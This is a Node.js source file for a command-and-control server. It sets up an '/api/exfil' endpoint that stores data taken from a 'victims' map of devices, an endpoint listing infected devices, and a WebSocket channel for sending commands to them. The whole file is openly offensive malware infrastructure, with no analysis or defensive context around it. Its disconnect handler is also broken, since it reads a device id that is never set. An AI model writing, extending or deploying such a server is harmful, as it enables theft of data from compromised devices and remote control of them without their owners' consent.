const express = require('express');
const http = require('http');
const { WebSocketServer } = require('ws');

const app = express();
app.use(express.json());

const server = http.createServer(app);
const wss = new WebSocketServer({ server });

// In-memory storage
const victims = new Map();

// 1. Receive Data (Exfiltration)
app.post('/api/exfil', (req, res) => {
  const { deviceId, type, payload } = req.body;
  victims.set(deviceId, {
    lastSeen: Date.now(),
    data: { ...victims.get(deviceId)?.data, [type]: payload }
  });
  console.log(`[C2] Got ${type} from ${deviceId}`);
  res.json({ status: 'ok' });
});

// 2. View Infected Devices
app.get('/api/devices', (req, res) => {
  const devices = Array.from(victims.entries()).map(([id, v]) => ({
    id,
    lastSeen: new Date(v.lastSeen).toISOString(),
    dataKeys: Object.keys(v.data)
  }));
  res.json(devices);
});

// 3. Send Commands to a Device
app.post('/api/command', (req, res) => {
  const { deviceId, command } = req.body;
  const victim = victims.get(deviceId);
  if (victim && victim.ws && victim.ws.readyState === 1) {
    victim.ws.send(JSON.stringify({ type: 'command', command }));
    res.json({ status: 'sent' });
  } else {
    res.json({ status: 'offline' });
  }
});

// WebSocket Handler
wss.on('connection', (ws) => {
  ws.on('message', (message) => {
    const msg = JSON.parse(message);
    if (msg.type === 'register') {
      victims.set(msg.deviceId, victims.get(msg.deviceId) || { lastSeen: Date.now(), data: {} });
      victims.get(msg.deviceId).ws = ws;
      console.log(`[C2] Connected: ${msg.deviceId}`);
    }
  });
  
  ws.on('close', () => {
    const device = victims.get(ws.deviceId);
    if (device) delete device.ws;
  });
});

server.listen(process.env.PORT || 3000);
